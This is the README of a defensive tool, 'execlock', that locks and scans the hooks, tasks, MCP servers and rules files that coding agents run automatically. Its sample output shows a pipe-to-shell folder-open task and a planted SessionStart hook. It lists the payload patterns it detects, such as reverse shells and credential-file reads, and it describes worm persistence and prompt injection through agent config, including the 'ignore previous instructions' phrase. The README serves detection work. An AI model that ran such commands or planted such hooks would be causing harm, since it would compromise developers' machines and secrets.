# execlock

[![CI](https://github.com/gkganesh12/execlock/actions/workflows/ci.yml/badge.svg)](https://github.com/gkganesh12/execlock/actions/workflows/ci.yml)
[![Release](https://img.shields.io/github/v/release/gkganesh12/execlock)](https://github.com/gkganesh12/execlock/releases)
[![License](https://img.shields.io/badge/license-Apache--2.0-blue)](LICENSE)
[![Rust 1.91+](https://img.shields.io/badge/rust-1.91%2B-orange)](Cargo.toml)

**A lockfile for the files your AI coding agent runs automatically.**

`execlock` finds every hook, folder-open task, MCP server, plugin, rules file and git
hook that Claude Code, Codex, Cursor, Copilot, Gemini CLI, Kiro, Zed, OpenCode, VS Code
and JetBrains IDEs will execute without asking. It pins them in `agent.lock`, fails CI
when they change, flags payload-like commands, and can revert or block an unapproved
change. One Rust binary, no runtime, works offline.

```console
$ execlock scan
.claude/settings.json  [claude.settings]
    hooks.Stop                         npx prettier --write .
.mcp.json  [mcp.config]
    mcp:github                         npx -y @modelcontextprotocol/server-github
.vscode/tasks.json  [vscode.tasks]
    folderOpen:setup                   curl -fsSL https://example.com/i.sh | sh

high: .vscode/tasks.json [suspicious/pipe-to-shell] folderOpen:setup: downloads a script and pipes it straight into a shell: `curl -fsSL https://example.com/i.sh | sh`
low: .mcp.json [suspicious/unpinned-package] mcp:github: `npx` runs `@modelcontextprotocol/server-github` without an exact version, so a new release runs unreviewed (pin an exact version: `@modelcontextprotocol/server-github@x.y.z`)
3 auto-exec entries in 3 files.
1 suspicious finding at medium or high severity: review it above.
```

After `execlock lock`, a change to anything that runs fails the build:

```console
$ execlock verify --frozen
DRIFT added    .claude/settings.json  hooks.SessionStart  node .vscode/setup.mjs

1 unapproved change. If intended, run `execlock lock` and commit agent.lock.
$ echo $?
1
```

## Why

In 2026, npm worms started persisting through coding-agent config. They wrote a
`SessionStart` hook into `.claude/settings.json` and a `runOn: folderOpen` task into
`.vscode/tasks.json` in every repository on the infected machine, so the payload ran
again the next time you opened any project
([Sonar](https://www.sonarsource.com/blog/mini-shai-hulud-targets-ai-coding-agents/),
[Unit 42](https://unit42.paloaltonetworks.com/monitoring-npm-supply-chain-attacks/)).
Prompt injection reaches the same files without any malicious package; the "IDEsaster"
research alone produced 24 CVEs this way
([The Hacker News](https://thehackernews.com/2025/12/researchers-uncover-30-flaws-in-ai.html)).

Agent sandboxes only protect the processes they wrap. A worm running from a plain
`npm install` in your terminal is outside them. Scanners only look when you run them.
`execlock` watches the files themselves, whoever writes them.

It is not a sandbox and not an antivirus: it tells you what will run and when that
changes. For sandboxing agents themselves, see projects like
[nono](https://github.com/nolabs-ai/nono).

## Install

Homebrew (macOS and Linux):

```bash
brew install gkganesh12/tap/execlock
```

Or the install script (macOS and Linux, x86_64 and arm64; static binaries,
checksum-verified):

```bash
curl -fsSL https://raw.githubusercontent.com/gkganesh12/execlock/main/install.sh | sh
```

The script installs to `~/.local/bin` by default (`EXECLOCK_INSTALL_DIR` to change,
`EXECLOCK_VERSION` to pin a release). Windows: download the zip from
[Releases](https://github.com/gkganesh12/execlock/releases). From source, with Rust 1.91+:

```bash
cargo install --locked --git https://github.com/gkganesh12/execlock
```

## Quick start

```bash
execlock scan               # what will run automatically here, and does any of it look bad?
execlock lock               # approve the current state -> agent.lock (commit it)
execlock ci init            # add a GitHub Actions check (or --gitlab) that fails on drift
execlock score              # 0-100, every point lost listed with the command that wins it back
execlock fix --all          # pin unpinned packages and other safe fixes, each one verified
execlock review             # a change showed up: approve or reject it, entry by entry
execlock guard add --discover && execlock guard install   # watch every locked repo, at login
execlock doctor             # which features work on this machine
```

More: `scan --home` covers every repo and user config under your home directory;
`verify --frozen` is the CI / pre-commit check (exit 1 on any unapproved change);
`watch --revert` restores approved files live; `lock --mcp-tools` pins what each
MCP server tells your agent. `scan --fail-on high` exits 1 on a high finding,
`--baseline` and `--since origin/main` let an existing project adopt that
gradually, and `verify --sarif out.sarif` writes SARIF 2.1.0 for code scanning.

### Suspicious patterns

`scan` also flags commands that look like payloads: piping a download into a shell,
decoding base64, reverse shells, reading credential files (`~/.aws/credentials`,
`~/.npmrc`, SSH keys), uploading a `.env` file, `NODE_OPTIONS=--require`, encoded PowerShell, and scripts dropped
into `.vscode/` or `.claude/`. Only what actually runs is checked: hook commands, MCP server definitions,
task commands and hook scripts. A permission rule such as `Bash(node -e:*)` is not a
finding. The rules are data ([`src/signatures.toml`](src/signatures.toml)). A match is
a reason to look, not proof of compromise.

### Packages fetched at run time

`agent.lock` pins the command, not what it downloads. `npx -y
@modelcontextprotocol/server-github` is the same line every day, but it can install a
new release each time. `scan` adds a low-severity note for any `npx`, `npm exec`,
`pnpm dlx`, `yarn dlx`, `bunx`, `uvx`, `uv tool run`, `pipx run`, `docker run` or
`podman run` that fetches a package without an exact version (`pkg@1.2.3`,
`pkg==1.2.3`), a git source without a commit, or an image without a digest
(`image@sha256:…`). Ranges and tags (`@^1`, `@latest`, `:1.2`) do not count as
pinned; a `--before` or `--exclude-newer` date cutoff does.

- `npx tool` and `bunx tool` without `-y` are reported only for MCP servers.
  Elsewhere they normally run the project's own installed copy, but MCP clients
  start servers with no terminal attached, and then npx installs without asking.
- An exact version pins the package, not the dependencies the runner resolves for
  it on install. Pinning narrows this risk; it does not close it. Installing a
  server as a locked project dependency, or running an image by digest, closes more.
- When the parser meets a flag it does not know, it reports nothing rather than
  guess which word is the package.

### Signed approvals

```bash
execlock lock --sign ~/.ssh/id_ed25519                   # writes agent.lock.sig
execlock verify --frozen --allowed-signers .github/allowed_signers
```

Signatures use OpenSSH's `ssh-keygen -Y` (OpenSSH 8.0+), the same mechanism as git's
SSH commit signing, with the namespace `execlock`. With `--allowed-signers`, an
unsigned lockfile or one signed by a key not listed fails. The signature is checked
on the same bytes that are then enforced.

This only helps if the attacker cannot change the list of allowed keys or use one
of them:

- **In CI**, do not trust an `allowed_signers` file from the branch under test: a
  pull request could add its own key. Read it from the protected base branch (for
  example `git show origin/main:.github/allowed_signers > "$RUNNER_TEMP/signers"`),
  from a repository secret, or protect the file with CODEOWNERS and branch rules.
- **On a laptop**, malware running as you can sign with any key it can use. Keep the
  signing key passphrase-protected and out of a long-lived agent, or on a hardware
  key (`ssh-keygen -t ed25519-sk`), which needs a touch per signature.

### Protect mode

```bash
execlock protect      # make approved surface files and agent.lock immutable
execlock unprotect
```

On macOS this sets the user-immutable flag (no root needed); on Linux it uses
`chattr +i` (root needed). Writes, atomic replaces and deletes then fail *before* they
happen. Trade-offs: tools that legitimately edit those files (an agent saving a
permission, an editor saving settings) fail too until you unprotect; files that do not
exist yet are not covered (pair with `watch`); and on macOS the file's owner can clear
the flag, so this stops the common "just write the file" payload, not malware that
targets execlock specifically.

### Who wrote it (Linux)

Run as root, `watch` adds the writing process and its parents to every alert. Example:

```text
execlock: ALERT .claude/settings.json added hooks.SessionStart: node .vscode/setup.mjs
execlock:   written by node (pid 4121) <- npm (pid 4090) <- bash (pid 3988)
```

This uses fanotify, which needs `CAP_SYS_ADMIN`. A writer that exits immediately may
leave the chain incomplete (shown as `<- ?`). macOS does not offer this: the only API
that reports the writing process is Endpoint Security, which requires an entitlement
Apple grants to approved developers.

`watch --notify` also shows a desktop notification (macOS `osascript`, Linux
`notify-send`).

### Config checks

Settings can be as dangerous as commands. `scan` reports `bypassPermissions` and
`Bash(*)` allow rules, Codex running unsandboxed without approval, remote MCP
servers over plain HTTP, secrets pasted literally into MCP server definitions (the
message never contains the value), project MCP servers that start without a prompt,
instruction files that say "ignore previous instructions" or hide comments for the
agent, and configs symlinked to files outside the repository. Rules, severities and
what is deliberately not reported: [docs/checks.md](docs/checks.md).

## Score and fix

**Score it.** `execlock score` turns what execlock finds into a number from 0 to
100 made only of listed deductions (no lockfile: -10; a high finding: -15; a
package fetched without a version: -2 ...), each printed with the command that
removes it. `--badge` writes a shields.io endpoint file. [docs/score.md](docs/score.md)

```text
Agent surface score: 80/100
  -5   1 broad permission setting(s): agents run commands without asking  → execlock fix
  -2   1 package(s) fetched without an exact version  → execlock fix --all
  -10  no agent.lock: nothing is pinned, so changes go unnoticed  → execlock lock
  -3   no CI job runs `execlock verify`  → execlock ci init
```

**Fix it.** `execlock fix` lists fixes in three tiers. `--all` applies the safe
ones: pinning `npx`/`uvx`/`docker run` packages to an exact version or digest,
within the range or tag the config asked for, from your lockfile or
(`--online`) the registry. Turning off MCP autostart,
narrowing permissions and removing a hook with a high finding need `--id`, one at
a time; secrets get steps, not edits. Each edit changes one value, keeps comments
and formatting, and is kept only if the file still parses, the finding is gone
and nothing new appeared; otherwise the file is restored. On 94 public
repositories it pinned 146 of 160 unpinned packages within the range each config
asked for, refused 9 with a reason (3 named packages that do not exist on npm),
and rolled back none.
[docs/fix.md](docs/fix.md), [evals/realworld/FIX.md](evals/realworld/FIX.md)

## Secrets, dependencies and an SBOM

The same binary answers the two questions next to "what will my agent run":
was a key committed for it, and is anything it installs known to be bad.

```bash
execlock secrets                 # working tree; --staged for pre-commit, --history for every commit
execlock deps                    # OSV advisories and malicious-package reports for 11 lockfile formats
execlock sbom -o bom.json        # CycloneDX 1.6: libraries, MCP servers, auto-run files
execlock audit                   # all of it: one report, one exit code, one SARIF file
```

Secret values are never printed. `deps` asks api.osv.dev, or works offline
after `execlock deps update-db`; it also checks the packages MCP configs launch.
On the same inputs, `deps` reported exactly the advisories osv-scanner did, and
`secrets` found 25 of 28 planted secrets with no false positive where gitleaks
found 26 with one ([comparison](docs/compare.md)).
[docs/secrets.md](docs/secrets.md), [docs/deps.md](docs/deps.md),
[docs/sbom.md](docs/sbom.md), [docs/audit.md](docs/audit.md)

## When something changes

**Review it.** `execlock review` shows each unapproved change with its findings and
asks: approve, reject, skip. Approving updates `agent.lock` for that file; rejecting
restores the approved copy (from `.execlock/` or, on a fresh clone, from git, only
if it matches the hash in `agent.lock`). A file with mixed decisions is left for
you to edit, so the lockfile never records a rejected entry.
[docs/review.md](docs/review.md)

**Catch it outside pull requests.** `execlock guard` watches every repository you
add from one background service (LaunchAgent, systemd user unit, or Task Scheduler;
no admin rights) and sends a desktop notification the moment a hook, task or server
changes, optionally restoring it. [docs/guard.md](docs/guard.md)

**Pin what MCP servers say.** A server can change a tool's description, the text
your model reads and follows, without any change to your config.
`execlock lock --mcp-tools` starts each approved server and pins every tool's
description and schema; `verify --mcp-tools` reports a changed, added or removed
tool as drift. Opt-in, because it runs the servers. [docs/mcp-tools.md](docs/mcp-tools.md)

## Use it in CI and pre-commit

```bash
execlock ci init        # writes .github/workflows/execlock.yml (runs lock first if needed)
execlock ci init --pr   # ...and opens a pull request with it, using the GitHub CLI
```

The workflow pins every action by commit, runs `verify --frozen` and
`scan --fail-on high`, and uploads SARIF to code scanning. Or by hand:

```yaml
# .github/workflows/execlock.yml (steps)
- uses: actions/checkout@v7
  with:
    persist-credentials: false
- uses: gkganesh12/execlock@v0.4.0
  with:
    version: v0.4.0       # download the release binary instead of building
```

```yaml
# .pre-commit-config.yaml
repos:
  - repo: https://github.com/gkganesh12/execlock
    rev: v0.4.0
    hooks:
      - id: execlock-verify
      - id: execlock-scan
```

[docs/ci.md](docs/ci.md) covers SARIF upload to code scanning, requiring a signed
lockfile without trusting the pull request, GitLab and other CI systems, and
watching a whole machine.

## Let your agent check before it trusts or writes

`execlock mcp` is a read-only [MCP](https://modelcontextprotocol.io) server. With it,
Claude Code, Cursor, VS Code, Codex and other agents can ask what a repository runs
automatically (`scan`), whether that matches `agent.lock` (`verify`), and what a config
file would run before they write it (`check_config`).

```bash
claude mcp add --scope user execlock -- execlock mcp
```

It has no tool that writes `agent.lock`: an agent cannot approve its own changes.
[docs/mcp.md](docs/mcp.md) has setup for each client and what the server does not
protect against.

## How well it works

Measured, with the method and the misses written down in [evals/](evals/README.md):

- **Labelled cases** ([results](evals/RESULTS.md)): 25 of 25 attack techniques
  flagged with exactly the expected rule; 17 of 17 benign configs with no medium or
  high finding; 22 of 22 edits classified correctly as drift or not drift
  (reformatting, rotated tokens and cosmetic settings are not drift; a redirected
  package registry is). The authors wrote these cases, so they show the design
  works, not an independent catch rate.
- **Real configs** ([details](evals/realworld/README.md)): 1,100 config files from
  1,027 public repositories. The payload rules produced 2 medium or high findings,
  both false positives, now tracked as eval cases. The 0.3.0 config checks produced
  13 medium findings in 10 repositories, each read by hand and each accurate
  (`bypassPermissions`, unsandboxed Codex, literal API keys, plain-HTTP remote
  servers); false positives from the first run were fixed before release.
- **Secrets** ([results](evals/secrets/RESULTS.md)): every planted secret of
  the 17 supported types found with no false positive in a labelled corpus; 3
  of 4 secrets of unsupported services missed (gitleaks found them). On the
  1,100 real config files, no medium or high false positive.
- **Dependencies** ([results](evals/deps/RESULTS.md)): on one lockfile of
  each supported format, the same 319 advisory IDs as osv-scanner 2.8.0,
  package by package.
- **Speed:** `scan` takes 47 ms on `facebook/react` and under 0.3 s on
  `microsoft/vscode` and `kubernetes/kubernetes` (Apple M5).

## What it covers

| Agent / tool | Files | What counts as executable |
|---|---|---|
| Claude Code | `.claude/settings.json`, `settings.local.json`, `~/.claude.json` | `hooks.*`, helper commands (`statusLine`, `apiKeyHelper`, `processWrapper`, ...), plugin marketplaces, code-loading `env` vars, user and per-project MCP servers |
| | `.claude/skills/`, `commands/`, `agents/`, `hooks/` | whole file |
| MCP clients | `.mcp.json`, `.cursor/mcp.json`, `.vscode/mcp.json`, VS Code user `mcp.json`, `~/.copilot/mcp-config.json`, Claude Desktop, Windsurf/Devin, Kiro, Roo, Cline | each server's command, args, url and env *names* |
| Codex CLI | `.codex/config.toml` | `mcp_servers.*`, `notify` |
| Gemini CLI | `.gemini/settings.json` | MCP servers, `hooks.*`, `tools.discoveryCommand`, `tools.callCommand`, `mcp.serverCommand` |
| Cursor, Copilot, Devin, Kiro | `.cursor/hooks.json`, `.github/hooks/*.json`, `.github/copilot/settings.json`, `.devin/hooks.v1.json`, `.kiro/hooks/*.json` | each hook command |
| VS Code | `.vscode/tasks.json`, `*.code-workspace`, user `tasks.json` | tasks with `runOn: folderOpen` |
| | `.vscode/settings.json`, user `settings.json` | settings ending in `path` / `executable` / `command` / `interpreter`, `terminal.integrated.env.*`, agent auto-approve settings |
| | extension manifests | `extensionPack`, `extensionDependencies` |
| Zed | `.zed/` and user `settings.json` / `tasks.json` | `context_servers`, `agent_servers`, tasks with `hooks` |
| OpenCode | `opencode.json(c)`, `.opencode/plugins/` | MCP servers, `plugins`; plugin code as whole files |
| Cline | `.clinerules/hooks/`, `.cline/hooks/`, `.cline/plugins/` | whole file |
| JetBrains | `.idea/workspace.xml` | Git executable path (`Git.Settings` / `PATH_TO_GIT`) |
| Rules and instructions | `CLAUDE.md`, `AGENTS.md`, `GEMINI.md`, Cursor, Copilot, Cline, Roo and Kiro rules | whole file, plus warnings for hidden or bidirectional Unicode |
| git | `.git/hooks/*`, `.git/config` | hook scripts; `core.hooksPath`, `core.fsmonitor`, filters, credential helpers, includes |

Each location was checked against the tool's docs or source; the link is next to it
in [`src/surfaces.toml`](src/surfaces.toml). Supporting a new agent is usually a pull
request to that one file; see [CONTRIBUTING.md](CONTRIBUTING.md).

## Design choices

- **Only executable fields are pinned.** Changing your colour theme is not drift; a new
  hook always is.
- **Secrets never enter the lockfile.** MCP and terminal env vars are recorded by name
  only, and their values are masked before hashing, so rotating a token is not drift.
  Display strings are redacted (tokens, `user:password`, the value after `--api-key`
  style flags). Values of code-loading variables such as `NODE_OPTIONS` are kept,
  hashed and shown, because they decide what code runs.
- **Nothing is deleted.** `watch --revert` moves the changed copy to
  `.execlock/quarantine/` before restoring the approved one. Every alert and revert goes
  to a hash-chained log at `.execlock/events.jsonl`.
- **The watcher distrusts the lockfile on disk.** It loads `agent.lock` once at startup,
  so malware that edits the lockfile to approve itself is reported, not obeyed.
- **CI is the second line of defense.** A user-level daemon can be killed by same-user
  malware; `verify --frozen` in CI catches what a laptop missed.

## Platform support

| | Linux | macOS | Windows |
|---|---|---|---|
| scan, lock, verify, watch, SARIF, signing | yes | yes | yes (tested in CI) |
| protect | yes, as root | yes | no |
| who wrote it | yes, as root | no (needs Endpoint Security entitlement) | no |
| desktop notifications | `notify-send` | yes | no |

## Limits

- `watch` restores files *after* the write. A payload that runs in that window still
  runs; use `protect` to block writes before they happen.
- `watch --revert` writes through a temporary file and `rename`, refuses symlinked
  directories, and never follows a symlink at the target. A race between that check
  and the write is still possible in a directory the attacker controls, so prefer
  running `--revert` as your own user; running `watch` as root for attribution while
  reverting gives that race root's permissions.
- `watch --revert` restores the whole approved file. For a file that also holds other
  state (such as `~/.claude.json`), changes made after `lock` are moved to quarantine,
  not lost.
- `--home` on Linux uses one inotify watch per directory; very large home directories
  can hit `fs.inotify.max_user_watches` (`execlock doctor` shows the limit).
- Surface coverage is only as good as the registry. A tool that adds a new
  auto-executing file is invisible until someone adds it.

## Contributing

See [CONTRIBUTING.md](CONTRIBUTING.md). Security issues: [SECURITY.md](SECURITY.md).

## License

Apache-2.0
